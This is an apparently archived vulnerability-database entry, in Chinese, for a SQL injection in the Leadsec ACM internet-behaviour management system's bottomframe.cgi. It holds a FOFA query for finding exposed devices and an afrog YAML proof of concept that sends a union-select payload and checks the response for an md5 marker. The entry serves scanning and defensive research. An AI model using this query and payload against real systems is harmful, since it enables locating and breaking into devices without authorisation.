---
title: 'leadsec-acm-bottomframe-cgi-sqli: 网御 ACM 上网行为管理系统bottomframe.cgi SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 网御ACM上网行为管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/leadsec-acm-bottomframe-cgi-sqli.yaml
biupoc_url: https://poc.biu.life/ti/UTVUk-t6lzrdZlblHSghdpEh3FGtk9e5a2hVCAfqkTkQV9Qkk6mbuOwKucflU_ASrQsjtGdEx4PEJ84oA38ifOPg6xJQfW1rjAQtPyr4UzeymOR15_QmPMzkr8ld5XRK1rpe-qNFvkdb-glF7c7MQksEpfeXog
references:
- https://www.cnblogs.com/pursue-security/p/17664171.html
- https://blog.csdn.net/weixin_48539059/article/details/134873821
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BE%A1-ACM%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-bottomframe.cgi-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E5%BE%A1%20ACM%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20bottomframe.cgi%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/2778.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-69422
- https://cn-sec.com/archives/1998455.html
- https://github.com/zan8in/pocwiki/blob/main/%E7%BD%91%E5%BE%A1_ACM_%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fbottomframe.cgi_SQL_%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E7%BD%91%E5%BE%A1%20ACM%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20bottomframe.cgi%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- http://sxxdckj.com/cms/a/bei-jing-wang-yu-xing-yun-xin-xi-ji-shu-you-xian-gong-si-wang-yu-shang-wang-xing-wei-guan-li-xi-tong-Leadsec-ACM-cun-zai-SQL-zhu-ru-lou-dong.html
---

# leadsec-acm-bottomframe-cgi-sqli: 网御 ACM 上网行为管理系统bottomframe.cgi SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UTVUk-t6lzrdZlblHSghdpEh3FGtk9e5a2hVCAfqkTkQV9Qkk6mbuOwKucflU_ASrQsjtGdEx4PEJ84oA38ifOPg6xJQfW1rjAQtPyr4UzeymOR15_QmPMzkr8ld5XRK1rpe-qNFvkdb-glF7c7MQksEpfeXog) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：网御ACM上网行为管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="网御星云-上网行为管理系统"

## PoC

```yaml
id: leadsec-acm-bottomframe-cgi-sqli

info:
  name: 网御 ACM 上网行为管理系统bottomframe.cgi SQL 注入漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: app="网御星云-上网行为管理系统"
  tags: leadsec,sqli
  created: 2023/09/03

rules:
  r0:
    request:
      method: GET
      path: /bottomframe.cgi?user_name=%27))%20union%20select%20md5(1)%23
    expression: response.status == 200 && response.body.bcontains(b"c4ca4238a0b")
expression: r0()
```

独立文件：[`pocs/2025/2025_leadsec-acm-bottomframe-cgi-sqli-网御-acm-上网行为管理系统bottomframe-cgi-sql-注入漏洞.yaml`](../../pocs/2025/2025_leadsec-acm-bottomframe-cgi-sqli-网御-acm-上网行为管理系统bottomframe-cgi-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/leadsec-acm-bottomframe-cgi-sqli.yaml
- https://www.cnblogs.com/pursue-security/p/17664171.html
- https://blog.csdn.net/weixin_48539059/article/details/134873821
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BE%A1-ACM%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-bottomframe.cgi-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E5%BE%A1%20ACM%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20bottomframe.cgi%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/2778.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-69422
- https://cn-sec.com/archives/1998455.html
- https://github.com/zan8in/pocwiki/blob/main/%E7%BD%91%E5%BE%A1_ACM_%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fbottomframe.cgi_SQL_%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E7%BD%91%E5%BE%A1%20ACM%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20bottomframe.cgi%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- http://sxxdckj.com/cms/a/bei-jing-wang-yu-xing-yun-xin-xi-ji-shu-you-xian-gong-si-wang-yu-shang-wang-xing-wei-guan-li-xi-tong-Leadsec-ACM-cun-zai-SQL-zhu-ru-lou-dong.html
